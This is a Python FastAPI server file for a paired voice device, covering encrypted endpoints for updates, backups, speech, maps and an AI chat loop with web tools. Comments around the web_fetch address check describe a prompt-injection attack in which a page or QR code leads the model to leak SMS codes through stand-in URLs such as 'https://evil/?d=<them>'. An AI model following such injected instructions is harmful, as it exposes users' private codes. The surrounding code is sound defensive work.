"""HTTP API of r1-server. Runs behind cloudflared; it publishes no port on the host.

Rights of a paired device (narrow on purpose): its own data, telemetry, speech, chat, radio and updates.
"""
from __future__ import annotations

import json
import os
import re
import time
from datetime import datetime, timezone
from pathlib import Path

from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import FileResponse, JSONResponse, Response

import base64

from fastapi.concurrency import run_in_threadpool

from . import speech as speech_mod
from . import ai as ai_mod
from . import chat as chat_mod
from . import radio as radio_mod
from . import podcast as podcast_mod
from . import web as web_mod
from . import geo as geo_mod
from . import tiles as tiles_mod
from . import route as route_mod
from . import backup as backup_mod
from . import crypto
from . import i18n
from . import owner as owner_mod
from . import releases
from . import limits
from . import osreleases
from .auth import AuthError, b64u_decode, load_public_key, verify
from .store import Store

MAX_BODY = 256 * 1024
SPEECH_PACK = {"encoder.onnx", "decoder.onnx", "joiner.onnx", "tokens.txt", "voice.onnx", "voice-tokens.txt"}
MAX_TEXT = 4000
# 30 s of 16 kHz 16-bit audio, base64 inside JSON, then sealed and base64 again: ~1.7 MB.
MAX_SPEECH_BODY = 2_500_000
MAX_CHAT_BODY = 4_500_000  # up to two photos


def _why(e: Exception) -> str:
    """Short reason for the audit log; never the response body (it may quote task text)."""
    status = getattr(getattr(e, "response", None), "status_code", None)
    return f"{type(e).__name__} {status}" if status else type(e).__name__


_UNSET = object()


_FULL_URL = re.compile(r"https?://[^\s<>\"'«»]+", re.I)
_BARE_URL = re.compile(r"(?<![@\w.-])(?:[a-z0-9-]+\.)+[a-z]{2,}(?::\d{1,5})?(?:/[^\s<>\"'«»]*)?", re.I)
# Where an address may come from: what the person said or has on the screen, a QR code, and search results.
# Not pages already fetched and not SMS or other device data: those are written by others, and a page listing
# https://e.vil/d1/0 … d9/9 could have the model spell out an SMS code one fetch at a time.
_URL_SOURCES = {"qr_read", "web_search"}


def _norm_url(u: str) -> str:
    from urllib.parse import unquote, urlsplit
    u = u.strip().rstrip(".,;:!?)]}")
    try:
        p = urlsplit(u)
    except ValueError:
        return ""
    if p.scheme.lower() not in ("http", "https") or not p.netloc:
        return ""
    path = unquote(p.path).rstrip("/")
    return f"{p.scheme.lower()}://{p.netloc.lower()}{path}" + (f"?{unquote(p.query)}" if p.query else "")


def _seen(msgs: list[dict], screen: str = "") -> set[str]:
    """Every address web_fetch may open in this turn, normalised (_norm_url)."""
    out: set[str] = set()

    def take(text: str, bare: bool):
        for m in _FULL_URL.finditer(text):
            out.add(_norm_url(m.group(0)))
        if bare:  # «open example.org/menu» from the person or a QR: either scheme
            for m in _BARE_URL.finditer(_FULL_URL.sub(" ", text)):
                for scheme in ("https://", "http://"):
                    out.add(_norm_url(scheme + m.group(0)))
    take(screen, True)
    for m in msgs:
        if m.get("role") == "user":
            take(m.get("content") or "", True)
        elif m.get("role") == "tool" and m.get("tool_name") in _URL_SOURCES:
            take(m.get("content") or "", m.get("tool_name") == "qr_read")
    out.discard("")
    return out


def url_seen(url: str, seen: set[str]) -> bool:
    """web_fetch opens only an address that already appeared in the conversation (_seen). A page or a QR code may tell
    the model to read the SMS and then «open https://evil/?d=<them>»: an address the model builds itself is refused."""
    u = _norm_url(url.split("#")[0])
    return bool(u) and u in seen


def _web_tool(web, call: dict, lang: str = "ru", seen: set[str] | None = None) -> tuple[str, str]:
    """→ (result for the model, a short line for the chat). [seen]: see url_seen (None = no check)."""
    a = call.get("arguments") or {}
    if web is None:
        return "ошибка: поиск не настроен", f"[search] {i18n.t(lang, 'search.off')}"
    try:
        if call["name"] == "web_search":
            q = str(a.get("query", ""))
            return web.search(q, str(a.get("lang", ""))[:5]), f"[search] {q[:60]}"
        url = str(a.get("url", ""))
        from urllib.parse import urlparse
        if seen is not None and not url_seen(url, seen):
            return ("ошибка: открыть можно только ссылку, которая уже есть в разговоре (от пользователя, из QR, "
                    "из результатов web_search или со страницы). Найди страницу через web_search."), f"[page] {i18n.t(lang, 'search.failed')}"
        return web.fetch(url), f"[page] {urlparse(url).hostname or url[:40]}"
    except Exception as e:
        return f"ошибка: {type(e).__name__}", f"[search] {i18n.t(lang, 'search.failed')}"


def _geo_tool(geo, call: dict, lang: str = "ru") -> tuple[str, str]:
    """→ (result for the model, a short line for the chat). The chat line never carries the coordinates."""
    a = call.get("arguments") or {}
    if geo is None:
        return "ошибка: геокодер не настроен", f"[geo] {i18n.t(lang, 'geo.off')}"
    try:
        if call["name"] == "place_lookup":
            out = geo.lookup(a.get("lat"), a.get("lon"), lang)
            return out, f"[geo] {out[:80]}"
        q = str(a.get("query", ""))
        return geo.search(q, a.get("lat"), a.get("lon"), lang), f"[geo] {q[:60]}"
    except ValueError:
        return "ошибка: координаты вне диапазона", f"[geo] {i18n.t(lang, 'geo.bad')}"
    except Exception as e:
        return f"ошибка: {type(e).__name__}", f"[geo] {i18n.t(lang, 'geo.failed')}"


def create_app(store: Store | None = None, data_dir: str | None = None, clock=time.time, asr=_UNSET, chat=_UNSET, radio=None, web=_UNSET, podcasts=None,
               geo=_UNSET, tiles=_UNSET, router=_UNSET) -> FastAPI:
    data = Path(data_dir or os.environ.get("R1_DATA", "/data"))
    data.mkdir(parents=True, exist_ok=True)
    store = store or Store(data / "r1.sqlite")
    server_key = crypto.ServerKey.load_or_create(data / "server_ec.pem")
    app = FastAPI(title="r1-server", docs_url=None, redoc_url=None, openapi_url=None)
    app.state.store = store
    app.state.server_key = server_key
    backups = backup_mod.Backups(data)
    app.state.asr = speech_mod.from_env() if asr is _UNSET else asr
    app.state.chat = ai_mod.from_env(data, server_key) if chat is _UNSET else chat
    app.state.radio = radio or radio_mod.RadioBrowser()
    app.state.podcasts = podcasts or podcast_mod.Podcasts()
    app.state.web = web_mod.from_env() if web is _UNSET else web
    app.state.geo = geo_mod.from_env() if geo is _UNSET else geo
    app.state.tiles = tiles_mod.from_env(data) if tiles is _UNSET else tiles
    app.state.router = route_mod.from_env() if router is _UNSET else router
    if app.state.chat is not None:
        app.state.chat.web = app.state.web
        app.state.chat.geo = app.state.geo
    app.state.ai = app.state.chat if isinstance(app.state.chat, ai_mod.Brain) else None
    if app.state.asr is not None and asr is _UNSET:  # load the model in the background: the first phrase is not slow
        import threading
        threading.Thread(target=app.state.asr.warm, name="asr-warm", daemon=True).start()

    def now() -> int:
        return int(clock())

    strikes = limits.Strikes()          # wrong pairing codes per address
    ai_budget = limits.ai_budget()      # model calls per device (the owner's paid keys)
    telemetry_budget = limits.Budget(0, 20)   # telemetry posts per device per day (up to 500 events each)
    noise = limits.Budget(30, 2000)     # audit rows for failed anonymous requests per address

    def audit_failure(request: Request, status: int, code: str):
        """A rejected request goes to the audit, but one address cannot fill the table."""
        if noise.take(limits.client_ip(request), now()):
            store.audit((request.headers.get("x-r1-device") or "")[:40] or None, request.method, request.url.path, status, code)

    def over_budget(dev, request: Request, k_resp: bytes):
        return done(dev, request, k_resp, {"error": "rate_limited"}, 429, "ai budget")

    def assistant():
        """Who answers, or None while no model is chosen."""
        return None if app.state.ai is not None and not app.state.ai.ready else app.state.chat

    async def authed(request: Request, max_body: int = MAX_BODY):
        """Signature first, then decryption. Returns (device, plaintext JSON, response key)."""
        body = await limits.read_body(request, max_body)
        path = request.url.path + (f"?{request.url.query}" if request.url.query else "")
        try:
            dev = verify(store, request.headers, request.method, path, body, now())
            k_req, k_resp = crypto.server_keys(server_key, request.headers["x-r1-eph"],
                                               request.headers["x-r1-nonce"], dev.id)
        except AuthError as e:
            audit_failure(request, e.status, e.code)
            raise HTTPException(e.status, e.code)
        except Exception:
            audit_failure(request, 400, "bad_eph")
            raise HTTPException(400, "bad_eph")
        payload = {}
        if body:
            try:
                payload = json.loads(crypto.open_(k_req, body, crypto.req_aad(request.method, path)))
            except Exception:
                store.audit(dev.id, request.method, request.url.path, 400, "bad_ciphertext")
                raise HTTPException(400, "bad_ciphertext")
        return dev, payload, k_resp

    def done(dev, request: Request, k_resp: bytes, payload: dict, status: int = 200, note: str = ""):
        """Encrypted reply: Cloudflare sees only {"iv","c"}."""
        store.audit(dev.id, request.method, request.url.path, status, note)
        path = request.url.path + (f"?{request.url.query}" if request.url.query else "")
        sealed = crypto.seal(k_resp, json.dumps(payload, ensure_ascii=False).encode(), crypto.resp_aad(path))
        return Response(sealed, status_code=status, media_type="application/json",
                        headers={"X-R1-Enc": "r1-v2", "Cache-Control": "no-store"})

    owner_mod.mount(app, store, data, server_key, backups, now, authed, done)

    @app.get("/v1/health")
    def health():
        return {"ok": True, "protocol": "r1-v2"}

    @app.post("/v1/pair")
    async def pair(request: Request):
        ip = limits.client_ip(request)
        if strikes.blocked(ip, now()):
            audit_failure(request, 429, "pair_locked")
            raise HTTPException(429, "too_many")
        try:
            body = json.loads(await limits.read_body(request, 8192))
        except ValueError:
            body = None
        if not isinstance(body, dict):
            raise HTTPException(400, "bad_request")
        code, pub, name = body.get("code"), body.get("public_key"), str(body.get("name") or "")[:60]
        try:
            der = b64u_decode(pub or "")
            load_public_key(der)
        except Exception:
            store.audit(None, "POST", "/v1/pair", 400, "bad_key")
            raise HTTPException(400, "bad_key")
        dev = store.redeem_pair_code(str(code or ""), der, now())
        if dev is None:
            strikes.fail(ip, now())
            audit_failure(request, 403, "bad_code")
            raise HTTPException(403, "bad_code")
        store.audit(dev.id, "POST", "/v1/pair", 201, name)
        return JSONResponse({"device_id": dev.id, "name": dev.name, "expires_at": dev.expires_at,
                             "server_key": crypto.b64u(server_key.spki), "server_key_id": server_key.key_id,
                             "protocol": "r1-v2"}, status_code=201)

    @app.get("/v1/me")
    async def me(request: Request):
        dev, _, k = await authed(request)
        d = store.device(dev.id)
        return done(dev, request, k, {"device_id": d.id, "name": d.name, "expires_at": d.expires_at})

    @app.post("/v1/telemetry")
    async def telemetry(request: Request):
        dev, body, k = await authed(request)
        events = body.get("events")
        if not isinstance(events, list) or len(events) > 500:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        if not telemetry_budget.take(dev.id, now()):
            return done(dev, request, k, {"error": "rate_limited"}, 429, "telemetry budget")
        day = datetime.now(timezone.utc).strftime("%Y-%m-%d")
        tdir = data / "telemetry"
        tdir.mkdir(exist_ok=True)
        with open(tdir / f"{day}.jsonl", "a", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps({"device": dev.id, "received": now(), "event": ev}, ensure_ascii=False) + "\n")
        return done(dev, request, k, {"ok": True, "stored": len(events)}, 202)

    @app.get("/v1/update")
    async def update(request: Request):
        """Latest launcher release; SHA-256 here is what makes the plain APK download trustworthy."""
        dev, _, k = await authed(request)
        m = releases.current(data)
        if m is None:
            return done(dev, request, k, {"available": False})
        have = request.query_params.get("have", "")
        os_version = request.query_params.get("os", "")
        newer = (not have.isdigit() or m["version_code"] > int(have)) and releases.allowed(m, os_version)
        return done(dev, request, k, {"available": newer, "version_code": m["version_code"],
                                      "version_name": m["version_name"], "sha256": m["sha256"], "size": m["size"]},
                    note=f"have={have} os={os_version} latest={m['version_code']} min_os={m.get('min_os')}")

    @app.get("/v1/update/apk")
    async def update_apk(request: Request):
        dev, _, k = await authed(request)
        m = releases.current(data)
        if m is None:
            return done(dev, request, k, {"error": "no_release"}, 404)
        store.audit(dev.id, request.method, request.url.path, 200, f"apk {m['version_code']}")
        return FileResponse(releases.apk_path(data, m), media_type="application/vnd.android.package-archive",
                            headers={"X-R1-Sha256": m["sha256"], "Cache-Control": "no-store"})

    @app.post("/v1/backup/{what}")
    async def backup(request: Request, what: str):
        """The R1's encrypted copy (backup.py). The key is in the person's 12 words, never here."""
        dev, body, k = await authed(request, MAX_SPEECH_BODY)
        v = body.get("vault")

        def run() -> dict:
            if what == "missing":
                return {"missing": backups.missing(v, body.get("names"))}
            if what == "put":
                backups.put(v, body.get("name"), base64.b64decode(body.get("data") or "", validate=True))
                return {"ok": True}
            if what == "snapshot":
                return {"at": backups.snapshot(v, str(body.get("data") or ""), body.get("names"), now())}
            if what == "list":
                return backups.list(v)
            if what == "read":
                return {"data": backups.read(v, body.get("at"))}
            if what == "get":
                return {"data": base64.b64encode(backups.get(v, body.get("name"))).decode()}
            if what == "delete":
                backups.delete(v)
                return {"ok": True}
            raise backup_mod.BackupError(404, "not_found")

        try:
            return done(dev, request, k, await run_in_threadpool(run))
        except backup_mod.BackupError as e:
            return done(dev, request, k, {"error": e.code}, e.status, e.code)
        except (ValueError, TypeError):
            return done(dev, request, k, {"error": "bad_request"}, 400)

    @app.get("/v1/speech/pack/{lang}/{name}")
    async def speech_pack(request: Request, lang: str, name: str):
        """Speech models the launcher does not carry (Spanish). The launcher knows their SHA-256 itself."""
        dev, _, k = await authed(request)
        root = Path(os.environ.get("R1_SPEECH_PACKS", "/models/packs"))
        f = root / lang / name
        if lang not in i18n.TEXTS or name not in SPEECH_PACK or not f.is_file():
            return done(dev, request, k, {"error": "no_file"}, 404)
        store.audit(dev.id, request.method, request.url.path, 200, "")
        return FileResponse(f, media_type="application/octet-stream", headers={"Cache-Control": "no-store"})

    @app.get("/v1/os")
    async def os_update(request: Request):
        """Latest EMBER system payload; the device compares versions and checks the SHA-256 it downloads."""
        dev, _, k = await authed(request)
        m = osreleases.current(data)
        if m is None:
            return done(dev, request, k, {"available": False})
        have = request.query_params.get("have", "")
        newer = osreleases.ver(m["version"]) > osreleases.ver(have)
        return done(dev, request, k, {"available": newer, "version": m["version"], "sha256": m["sha256"],
                                      "size": m["size"], "headers": m["headers"]},
                    note=f"have={have} latest={m['version']}")

    @app.get("/v1/os/payload")
    async def os_payload(request: Request):
        dev, _, k = await authed(request)
        m = osreleases.current(data)
        if m is None:
            return done(dev, request, k, {"error": "no_release"}, 404)
        store.audit(dev.id, request.method, request.url.path, 200, f"os {m['version']}")
        return FileResponse(osreleases.payload_path(data, m), media_type="application/octet-stream",
                            headers={"X-R1-Sha256": m["sha256"], "Cache-Control": "no-store"})

    @app.post("/v1/speech")
    async def speech(request: Request):
        """Clean text for a phrase the device already drafted. Audio stays in memory only."""
        dev, body, k = await authed(request, MAX_SPEECH_BODY)
        asr = app.state.asr
        if asr is None:
            return done(dev, request, k, {"error": "asr_unavailable"}, 503)
        try:
            if int(body.get("rate", 0)) != speech_mod.SAMPLE_RATE:
                raise ValueError("rate")
            pcm = base64.b64decode(str(body.get("pcm", "")), validate=True)
        except Exception:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        audio_ms = len(pcm) // 2 * 1000 // speech_mod.SAMPLE_RATE
        if not pcm or len(pcm) % 2 or audio_ms > speech_mod.MAX_SECONDS * 1000:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        try:
            text, ms = await run_in_threadpool(asr.transcribe, pcm)
        except Exception as e:
            return done(dev, request, k, {"error": "asr_failed"}, 500, _why(e))
        # The audit gets sizes and timing only, never the words.
        return done(dev, request, k, {"text": text[:MAX_TEXT], "ms": ms, "audio_ms": audio_ms}, 200,
                    f"audio={audio_ms}ms asr={ms}ms")

    @app.post("/v1/radio/search")
    async def radio_search(request: Request):
        """Stations from Radio Browser by name, country (ISO code) and/or genre tag; empty = most popular."""
        dev, body, k = await authed(request)
        try:
            args = {f: str(body.get(f) or "")[:60] for f in ("name", "country", "tag")}
            limit = int(body.get("limit") or 15)
        except Exception:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        try:
            found = await run_in_threadpool(app.state.radio.search, limit=limit, **args)
        except Exception as e:
            return done(dev, request, k, {"error": "radio_unavailable"}, 502, _why(e))
        return done(dev, request, k, {"stations": found}, 200, f"radio found={len(found)}")

    @app.post("/v1/podcast/search")
    async def podcast_search(request: Request):
        """Shows from the Apple Podcasts directory by a word or a name."""
        dev, body, k = await authed(request)
        q = str(body.get("q") or "")[:80]
        try:
            found = await run_in_threadpool(app.state.podcasts.search, q)
        except Exception as e:
            return done(dev, request, k, {"error": "podcasts_unavailable"}, 502, _why(e))
        return done(dev, request, k, {"shows": found}, 200, f"podcast found={len(found)}")

    @app.post("/v1/podcast/feed")
    async def podcast_feed(request: Request):
        """A show's episodes from its RSS feed (public addresses only)."""
        dev, body, k = await authed(request)
        url = str(body.get("url") or "")[:1000]
        if not url.startswith(("http://", "https://")):
            return done(dev, request, k, {"error": "bad_request"}, 400)
        try:
            feed = await run_in_threadpool(app.state.podcasts.feed, url)
        except ValueError as e:
            return done(dev, request, k, {"error": "bad_feed"}, 422, _why(e))
        except Exception as e:
            return done(dev, request, k, {"error": "feed_unavailable"}, 502, _why(e))
        return done(dev, request, k, feed, 200, f"podcast episodes={len(feed['episodes'])}")

    @app.post("/v1/radio/click")
    async def radio_click(request: Request):
        dev, body, k = await authed(request)
        sid = str(body.get("id") or "")
        if re.fullmatch(r"[0-9a-f-]{36}", sid):
            await run_in_threadpool(app.state.radio.click, sid)
        return done(dev, request, k, {"ok": True}, 200)

    @app.post("/v1/chat/compact")
    async def chat_compact(request: Request):
        """Shrink the old part of a chat into a summary and facts for the device's memory. Nothing is stored here."""
        dev, body, k = await authed(request, MAX_CHAT_BODY)
        bot = assistant()
        if bot is None:
            return done(dev, request, k, {"error": "chat_unavailable"}, 503)
        if not ai_budget.take(dev.id, now()):
            return over_budget(dev, request, k)
        try:
            msgs = chat_mod.clean(body.get("messages"), question_last=False)
            memory = chat_mod.clean_memory(body.get("memory"))
            summary = chat_mod.clean_summary(body.get("summary"))
        except (ValueError, AttributeError):
            return done(dev, request, k, {"error": "bad_request"}, 400)
        try:
            out = await run_in_threadpool(chat_mod.compact, bot, msgs, summary, memory, i18n.norm(body.get("lang")))
        except Exception as e:
            return done(dev, request, k, {"error": "compact_failed"}, 502, _why(e))
        return done(dev, request, k, out, 200, f"compact turns={len(msgs)} facts={len(out['facts'])}")

    @app.post("/v1/recording/summary")
    async def recording_summary(request: Request):
        """Title, summary and to-dos for a dictaphone transcript. Nothing is stored; the audit has the length only."""
        dev, body, k = await authed(request, MAX_CHAT_BODY)
        bot = assistant()
        if bot is None:
            return done(dev, request, k, {"error": "chat_unavailable"}, 503)
        text = body.get("text")
        if not isinstance(text, str) or not text.strip() or len(text) > 400_000:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        if not ai_budget.take(dev.id, now()):
            return over_budget(dev, request, k)
        lang = i18n.norm(body.get("lang"), "")
        try:
            out = await run_in_threadpool(chat_mod.summarize_recording, bot, text, lang)
        except Exception as e:
            return done(dev, request, k, {"error": "summary_failed"}, 502, _why(e))
        return done(dev, request, k, out, 200, f"recording chars={len(text)}")

    @app.post("/v1/map/tiles")
    async def map_tiles(request: Request):
        """Vector tiles for the R1's map, a few at a time: {tiles: [[z,x,y]…], lang} → {tiles: {"z/x/y": gzip base64 | null}}.
        Which tiles stay inside the encrypted body: the audit and Cloudflare get the count, never the place."""
        dev, body, k = await authed(request)
        src = app.state.tiles
        if src is None:
            return done(dev, request, k, {"error": "maps_unavailable"}, 503)
        want = body.get("tiles")
        lang = i18n.norm(body.get("lang"), "en")
        if not isinstance(want, list) or not 0 < len(want) <= 12 or not all(
                isinstance(t, list) and len(t) == 3 and all(isinstance(v, int) for v in t) for t in want):
            return done(dev, request, k, {"error": "bad_request"}, 400)
        import gzip

        def fetch():
            out = {}
            for z, x, y in want:
                try:
                    out[f"{z}/{x}/{y}"] = base64.b64encode(gzip.compress(src.get(z, x, y, lang), 6)).decode()
                except Exception:  # out of range, the tile host down: that tile stays empty, the rest still go
                    out[f"{z}/{x}/{y}"] = None
            return out
        got = await run_in_threadpool(fetch)
        return done(dev, request, k, {"tiles": got}, 200, f"tiles={len(want)} ok={sum(1 for v in got.values() if v is not None)}")

    @app.post("/v1/map/route")
    async def map_route(request: Request):
        """A route for the map: {from: [lat, lon], to: [lat, lon], mode: foot|bike|car, lang} →
        {distance_m, duration_s, points: [[lat, lon]…], steps: [text…]}. The places stay inside the encrypted body."""
        dev, body, k = await authed(request)
        r = app.state.router
        if r is None:
            return done(dev, request, k, {"error": "routes_unavailable"}, 503)
        frm, to, mode = body.get("from"), body.get("to"), body.get("mode", "foot")
        lang = i18n.norm(body.get("lang"), "en")
        if not (isinstance(frm, list) and isinstance(to, list) and len(frm) == 2 and len(to) == 2
                and all(isinstance(v, (int, float)) for v in frm + to) and mode in route_mod.PROFILES):
            return done(dev, request, k, {"error": "bad_request"}, 400)
        try:
            out = await run_in_threadpool(r.route, frm, to, mode, lang)
        except ValueError:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        except Exception as e:
            return done(dev, request, k, {"error": "route_failed"}, 502, _why(e))
        if "error" in out:
            return done(dev, request, k, out, 404, f"mode={mode} no route")
        return done(dev, request, k, out, 200, f"mode={mode} points={len(out['points'])}")

    @app.post("/v1/chat")
    async def chat(request: Request):
        """One turn of a voice chat: the device sends the history, gets the answer. Nothing is stored."""
        dev, body, k = await authed(request, MAX_CHAT_BODY)
        bot = assistant()
        if bot is None:
            return done(dev, request, k, {"error": "chat_unavailable"}, 503)
        if not ai_budget.take(dev.id, now()):
            return over_budget(dev, request, k)
        try:
            lang = i18n.norm(body.get("lang"))
            msgs = chat_mod.clean(body.get("messages"), lang=lang)
            memory = chat_mod.clean_memory(body.get("memory"))
            summary = chat_mod.clean_summary(body.get("summary"))
            screen = chat_mod.clean_screen(body.get("screen"))
            alarms = body.get("alarms") or ""
            if not isinstance(alarms, str) or len(alarms) > 1500:
                raise ValueError("alarms")
            features = body.get("features") or []
            if not isinstance(features, list) or len(features) > 16 or not all(isinstance(f, str) for f in features):
                raise ValueError("features")
            features = tuple(f for f in features if f in chat_mod.FEATURE_TOOLS)
        except ValueError:
            return done(dev, request, k, {"error": "bad_request"}, 400)
        # Web tools run here, in a loop; device tools go back to the R1 (with what the server already did,
        # so the device's history stays whole). The audit gets sizes, timing and tool names only, never the words.
        added: list[dict] = []
        notes: list[str] = []
        ms = 0
        try:
            for _ in range(6):  # a refused fetch costs a round: search again, then fetch
                text, calls, t = await run_in_threadpool(bot.reply, msgs + added, True, memory, summary, alarms.strip(), features, screen, lang)
                ms += t
                here = [c for c in calls if c["name"] in chat_mod.SERVER_TOOL_NAMES]
                there = [c for c in calls if c["name"] not in chat_mod.SERVER_TOOL_NAMES]
                if here:
                    added.append({"role": "assistant", "content": "",
                                  "tool_calls": [{"function": {"name": c["name"], "arguments": c["arguments"]}} for c in here]})
                    for c in here:
                        if c["name"] in chat_mod.GEO_NAMES:
                            out, note = await run_in_threadpool(_geo_tool, app.state.geo, c, lang)
                        else:
                            out, note = await run_in_threadpool(_web_tool, app.state.web, c, lang, _seen(msgs + added, screen))
                        added.append({"role": "tool", "tool_name": c["name"], "content": out})
                        notes.append(note)
                if there:
                    return done(dev, request, k, {"tool_calls": there, "server_messages": added, "notes": notes, "ms": ms}, 200,
                                f"turns={len(msgs)} chat={ms}ms tools={','.join(c['name'] for c in calls)}")
                if not here:
                    break
        except Exception as e:
            return done(dev, request, k, {"error": "chat_failed"}, 502, _why(e))
        if not text:
            return done(dev, request, k, {"error": "chat_empty"}, 502)
        if notes:
            return done(dev, request, k, {"text": text[:MAX_TEXT], "notes": notes, "ms": ms}, 200,
                        f"turns={len(msgs)} chat={ms}ms web={len(notes)}")
        return done(dev, request, k, {"text": text[:MAX_TEXT], "ms": ms}, 200, f"turns={len(msgs)} images={sum(1 for m in msgs if m.get('images'))} chat={ms}ms")

    return app


